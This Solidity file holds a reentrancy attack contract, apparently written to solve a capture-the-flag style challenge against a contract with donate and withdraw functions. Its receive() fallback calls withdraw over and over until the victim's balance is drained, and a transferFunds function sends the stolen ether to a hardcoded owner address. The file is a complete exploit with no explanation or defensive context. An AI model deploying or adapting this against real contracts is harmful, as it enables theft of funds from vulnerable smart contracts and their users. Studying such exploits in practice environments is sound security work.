// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IReentrancy {
    function donate(address _to) external payable;

    function withdraw(uint256 _amount) external;
}

contract ReentrancyAttack {
    address victim;
    address owner = 0x551C7733E5ff92F5fFFb7d2f78D306176774D218;
    
    constructor(address _victim) {
        victim = _victim;
    }

    function triggerReentrancyAttack() public {
        IReentrancy(victim).withdraw(0.001 ether);
    }

    function transferFunds() public {
        payable(owner).transfer(address(this).balance);
    }

    receive() external payable {
        if(address(victim).balance > 0) {
            IReentrancy(victim).withdraw(0.001 ether);
        }
    }
}